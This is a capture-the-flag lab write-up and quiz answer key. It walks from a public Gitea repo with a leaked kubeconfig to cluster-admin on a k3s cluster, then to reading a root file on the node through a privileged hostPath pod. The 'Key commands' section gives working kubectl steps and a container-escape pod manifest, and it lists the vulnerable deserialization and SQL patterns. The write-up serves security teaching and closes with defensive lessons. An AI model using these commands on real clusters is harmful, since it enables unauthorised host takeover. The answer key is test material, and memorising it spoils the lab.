# Lab Australia — Public GitOps Repo → Leaked kubeconfig → Privileged-Pod Container Escape

> **Safety & sharing note:** Live credentials and the final flag value are excluded from this write-up, matching the repo convention. The leaked MySQL password, the kubeconfig token, and the `/root/proof.txt` flag are described by role, not printed. This lab is a **35-question quiz (215 points, 70% to pass)** backed by a live single-node k3s cluster plus three source archives (`audit.zip`, `bank.zip`, `k8s.zip`); the final question is a hands-on root capture.

## Lab objective

One target, **sydney** (`176.16.205.27`), reachable through the Ops Box. It runs a single-node **k3s** cluster hosting a currency-exchange microservice platform. The quiz walks you from architecture recon → reading the leaked app source for vulnerabilities → abusing cluster misconfigurations → escaping a privileged container to read the root flag on the node.

Three archives are provided up front: a decompiled **audit-service** Spring Boot jar, a decompiled **bank/currency-converter** Spring Boot jar, and the cluster's **Kubernetes manifests**. Read all three before answering — most answers come straight from them.

## Architecture (single-node k3s)

A Traefik-fronted microservice stack:

| Component | Port(s) | Role / note |
| --- | --- | --- |
| **fe** | 80 | React frontend "Global Bank Exchange" (`secdojo/whales:prod`), ingress host `fe` |
| **api-gateway** | 8755 | gateway |
| **currency-converter** (bank app) | 80→8080 | **vulnerable app** — `ContentParsingFilter` deserialization buffet + Zip Slip |
| **currency-exchange** | 8000 | rate backend |
| **audit** | 80→8081 | **`privileged: true`, `runAsUser: 0`** + `audit-sa` bound to **cluster-admin** |
| **auth-server** | 80→9999 | **Keycloak** (`secdojo/whales-keycloak`), realm `3cn`, ingress `auth-server-io` |
| **rabbitmq** | 5672 / **15672** | AMQP + Management UI |
| **zipkin** | 9411 | distributed tracing |
| **ELK** | es 9200, logstash 5000/5044, kibana 5601 | + **filebeat** DaemonSet (`runAsUser: 0`, hostPath `/var/log/pods`, `/var/lib/rancher/k3s`) |
| **gitea** | **NodePort 32000/32001** | the only externally exposed service |
| **app-db** (MySQL) | 3306 | creds hardcoded in the manifest |

## Attack chain

```text
Gitea NodePort (sydney:32000)  — the only NodePort service
   -> /explore/repos: giteaadmin left repo "Dojo-GitOps" PUBLIC
   -> clone it: contains kubeconfig.yaml (+ deploy.sh)
kubeconfig.yaml
   -> server points at 127.0.0.1:6443; just override --server=https://176.16.205.27:6443
   -> it carries cluster-admin -> full kubectl over the cluster
Read the cluster + the two Spring Boot jars
   -> audit-service: SQL injection (concatenated native queries)
   -> currency-converter: ContentParsingFilter = JSON (Jackson default typing) / XML (XXE) /
      Java-object (ObjectInputStream) deserialization + CheckService Zip Slip
   -> MySQL password, Keycloak realm 3cn (brute-force disabled), passwords leaking into ELK
Privileged audit pod + cluster-admin
   -> deploy a privileged Pod with hostPath mount of /  (image: a cached one, e.g. mysql:8.0.28, IfNotPresent)
   -> cat /host/root/proof.txt                                   == ROOT FLAG (on the node)
```

## Questions and answers

### Recon & Kubernetes basics

| # | Q | Answer | Why |
| --- | --- | --- | --- |
| 1 | Exposed service on a NodePort? | **gitea** | only `type: NodePort` in `services.yml` (32000→3000, 32001→22) |
| 2 | Repo `giteaadmin` left public? | **Dojo-GitOps** | `/explore/repos` lists one public repo under `giteaadmin` |
| 3 | What is `kubeconfig.yml` for? | **store cluster connection details** | kubeconfig = API server URL + CA + user creds/context |
| 4 | How many nodes? | **1** | `kubectl get nodes` → one `control-plane,master` (k3s v1.33.5) |
| 5 | Services running? (multi) | **ELK Stack, RabbitMQ, Zipkin, Keycloak** | from manifests (not Redis/Postgres/GitLab/MongoDB — those are traps; it's MySQL + Gitea) |
| 6 | RabbitMQ Management port? | **15672** | `rabbitmq` svc `fe` port; 5672 is AMQP |
| 7 | Role of the `guest` user? | **administrator** | RabbitMQ default `guest`/`guest` has the `administrator` tag |
| 8 | ELK components? (multi) | **Kibana, Elasticsearch, Logstash, Filebeat** | all four deployed (Filebeat as a DaemonSet) |

### Ingress & secrets hygiene

| # | Q | Answer | Why |
| --- | --- | --- | --- |
| 9 | Critical ingress risk? | **backend services exposed directly via Ingress** | the privileged `audit` service is routed straight out through Traefik with no auth/TLS |
| 10 | Mitigation? | **deploy backends as ClusterIP without an Ingress rule** | keep sensitive services internal-only |
| 11 | MySQL password? | *(hardcoded in `app-db` env — value redacted here)* | `MYSQL_PASSWORD`/`MYSQL_ROOT_PASSWORD` in `depeloyments.yml` |
| 12 | How to reference secrets instead? | **`secretKeyRef`** | `env.valueFrom.secretKeyRef` is the K8s field |
| 13 | Kibana port? | **5601** | kibana svc/deploy |
| 14 | Kibana index pattern? | **currency-conversion-logs-YYYY.MM.dd-N** | Logstash output `index => "currency-conversion-logs-%{+YYYY.MM.dd}"` |
| 15 | Service leaking passwords in logs? | **Spring Security** | `SecurityConfig` logs "Using generated security password: …" (the fixed creds) via the Spring Security logger, shipped to ELK |
| 16 | Impact of the leaked password? | **anyone with access to the logs can authenticate to the service** | the real `user` credential (value redacted here) sits in the logs |
| 17 | FE admin panel — what can admin do? | **update / manage exchange rates** | FE bundle: "Manage Exchange Rates" / "Update Rate"; backend `/api/currency/rate` |

### Keycloak & JWT

| # | Q | Answer | Why |
| --- | --- | --- | --- |
| 18 | Keycloak used for? (multi) | **SSO, IAM, OpenID Connect, OAuth 2.0** | all four (plus SAML) |
| 19 | OIDC vs OAuth 2.0? | **OpenID = authentication, OAuth = authorization** | OIDC is an identity layer on top of OAuth |
| 20 | Realm name (besides Master)? | **3cn** | login URL `…/realms/3cn/…`; page title "3CN" |
| 21 | Brute-force detection enabled? | **no** | not enabled on the realm (and it's what lets you brute-force creds later) |
| 22 | Default JWT signing algorithm? | **RS256** | Keycloak signs tokens with RS256 by default |
| 23 | RS256 vs HS256? | **RS256 asymmetric, HS256 symmetric** | RSA key pair vs shared HMAC secret |

### Audit-service vulnerability

| # | Q | Answer | Why |
| --- | --- | --- | --- |
| 24 | Vulnerability in audit service? | **SQL injection** | `AuditRepository` native queries concatenate input: `WHERE user_id = '' \|\| :userId \|\| ''` |
| 25 | How to patch it? | **use parameterized queries** | real bind parameters / prepared statements |

### Bank-service deserialization (`ContentParsingFilter.java`)

| # | Q | Answer | Why |
| --- | --- | --- | --- |
| 26 | File implementing the deserializations? | **ContentParsingFilter.java** | switches on `Content-Type` |
| 27 | Deserializations implemented? (multi) | **JSON, XML, Java Object** | (+ a zip handler → Zip Slip); PHAR/Marshmallow are non-Java traps |
| 28 | What makes JSON deser. vulnerable? | **`enableDefaultTyping()` is called** | Jackson polymorphic typing → gadget-class instantiation |
| 29 | What makes XML deser. vulnerable? | **`FEATURE_SECURE_PROCESSING` set to `false`** | disables XXE protection (XInclude is enabled too — secondary vector) |
| 30 | What makes Object deser. vulnerable? | **`ObjectInputStream` initialized with untrusted user data** | `new ObjectInputStream(request.getInputStream()).readObject()` |
| 31 | ZIP feature vulnerable? What is it? | **Zip Slip** | `new File(extractPath, entry.getName())` with no path sanitization |
| 32 | More vulns in the same file (`CheckService`)? (multi) | *(submitted Path traversal + Unrestricted file upload + Information leak — marked incorrect; see note)* | `readFile()` = path traversal + info leak; `saveFile()` = unrestricted upload. The exact expected set was scored differently (likely it wanted RCE included, or path traversal excluded as a Zip-Slip duplicate). **Open item.** |

### Privileged pod → root (the finale)

| # | Q | Answer | Why |
| --- | --- | --- | --- |
| 33 | Dangerous misconfiguration of the `audit` pod? | **Privileged container** | `securityContext: {privileged: true, runAsUser: 0, allowPrivilegeEscalation: true}` |
| 34 | Impact of that misconfiguration? | **Container escape** | full host/node access from inside the container |
| 35 | Exploit it, capture `/root/proof.txt` | *(captured and submitted — value redacted here)* | privileged + hostPath `/` pod → read the flag off the node |

## Key commands

### Stage 1 — find and clone the public repo

```bash
# Gitea is the only NodePort service (from k8s/services.yml)
curl -s "http://176.16.205.27:32000/explore/repos"            # lists giteaadmin/Dojo-GitOps
git clone http://176.16.205.27:32000/giteaadmin/Dojo-GitOps.git
# repo contains: kubeconfig.yaml, deploy.sh
```

### Stage 2 — turn the leaked kubeconfig into cluster-admin

```bash
# the kubeconfig's server is 127.0.0.1:6443 — override it to the node's real IP
K="kubectl --server=https://176.16.205.27:6443 --insecure-skip-tls-verify --kubeconfig=./Dojo-GitOps/kubeconfig.yaml"
$K get nodes            # 1 node: ip-176-16-205-27, control-plane,master, k3s
$K get pods -A          # the whole stack
$K auth can-i --list    # confirms broad/cluster-admin access
```

Port-forwarding internal services for the quiz (RabbitMQ, Kibana, Elasticsearch):

```bash
$K port-forward svc/rabbitmq 15672:15672 &      # guest/guest -> tags: administrator
$K port-forward svc/elasticsearch 9200:9200 &   # curl :9200/_cat/indices -> currency-conversion-logs-*
```

Reaching the ingress-only apps (host-based routing through Traefik on the node):

```bash
echo "176.16.205.27 fe currency-converter audit auth-server-io" | sudo tee -a /etc/hosts
curl -s -H "Host: fe" http://176.16.205.27/            # FE SPA
curl -s -H "Host: auth-server-io" "http://176.16.205.27/auth/realms/3cn/.well-known/openid-configuration"
```

### Stage 3 — exploit the privileged pod to read the root flag (Q35)

Cluster-admin + the cluster's willingness to run `privileged`/`hostPath` pods = trivial node compromise. Deploy a privileged pod that bind-mounts the host root and read the flag:

```bash
cat <<'EOF' | $K apply -f -
apiVersion: v1
kind: Pod
metadata:
  name: flagread
spec:
  containers:
  - name: c
    image: mysql:8.0.28          # an image already cached on the node (no internet egress)
    imagePullPolicy: IfNotPresent # critical: never try to pull
    command: ["sleep","3600"]
    securityContext:
      privileged: true
    volumeMounts:
    - { name: h, mountPath: /host }
  volumes:
  - name: h
    hostPath: { path: / }
EOF

$K wait --for=condition=Ready pod/flagread --timeout=120s
$K exec flagread -- cat /host/root/proof.txt     # the root flag (redacted here)
$K delete pod flagread --force --grace-period=0  # cleanup
```

## Tooling notes

- **The kubeconfig points at `127.0.0.1:6443`.** It was written for on-node use. From the Ops Box, override the API endpoint with `--server=https://176.16.205.27:6443 --insecure-skip-tls-verify` — the embedded credentials still authenticate.
- **No image pulls on the node.** sydney has no internet egress, so a pod referencing an uncached image (or `:latest` with the default `Always` pull policy) hangs in `ImagePullBackOff`. Use an image a running pod already uses **and** set `imagePullPolicy: IfNotPresent`. `busybox:latest` failed (default `Always`); `secdojo/whales-audit:latest` failed (not resolvable in containerd's tag list); **`mysql:8.0.28`** (the `app-db` image, a normal Docker Hub pull) worked.
- **Reading a host file needs no `mount` binary.** A `hostPath: { path: / }` volume mounts the node's root filesystem into the pod; just `cat /host/root/proof.txt`. This sidesteps slim images (the `audit` jar container lacks `mount`) and avoids guessing the host's block-device name.
- **Watch which shell you're in.** It's easy to paste a `kubectl` block into an open `kubectl exec … -- /bin/sh` session by mistake — the container has no `kubectl` and you get `kubectl: not found`. `exit` back to the Ops Box prompt first.
- **Ingress-only services** are reachable by sending the right `Host:` header to the node's Traefik (port 80), no DNS needed.

## Security lessons

- **A public GitOps repo is a cluster takeover waiting to happen.** `giteaadmin` leaving `Dojo-GitOps` public — with a `kubeconfig.yaml` in it — handed out cluster-admin to anyone who browsed `/explore/repos`. Never commit kubeconfigs/tokens; keep infra repos private; rotate any credential that touches a repo.
- **`privileged: true` is container escape by definition.** Combined with cluster-admin RBAC on a service account and hostPath-happy policy, a single privileged pod = root on the node. Enforce Pod Security Admission (restricted), ban `privileged`/`hostPath`/`runAsUser: 0`, and scope service accounts far below `cluster-admin`.
- **Secrets don't belong in manifests or logs.** The MySQL password sat in plaintext env vars; the app's fixed login password was printed to stdout and shipped into Kibana. Use K8s Secrets (`secretKeyRef`), and never log credentials.
- **Deserialization of untrusted input is RCE.** Jackson `enableDefaultTyping()`, `ObjectInputStream.readObject()` on request bodies, and XML parsing with secure-processing disabled are each individually critical. Don't deserialize attacker-controlled data into arbitrary types; disable default typing; harden XML factories.
- **Parameterize every query.** The audit service's string-concatenated native queries are textbook SQLi — bind parameters, don't build SQL from input.

## Interview summary

> The only externally exposed service was a Gitea instance on a NodePort. Its admin had left a repository public, and that repo contained a kubeconfig — I just repointed its server address from localhost to the node's IP and it gave me cluster-admin over the whole k3s cluster. From there I mapped the microservice stack and read the leaked Spring Boot source: SQL injection in the audit service, a filter in the currency app that deserialized JSON, XML, and Java objects unsafely plus a Zip Slip, a MySQL password hardcoded in the manifest, and the app's login password being printed into the ELK logs. For the root flag, the `audit` pod was configured `privileged: true` with `runAsUser: 0`. Using my cluster-admin access I deployed a privileged pod that bind-mounted the node's root filesystem — being careful to use an image already cached on the node since it had no internet — and read `/root/proof.txt` straight off the host. End to end it was: public repo → leaked kubeconfig → cluster-admin → privileged-pod container escape → node root.

*Quiz: 34/35 answered correctly · ~211/215 points (Q32's exact expected set remained an open item)*
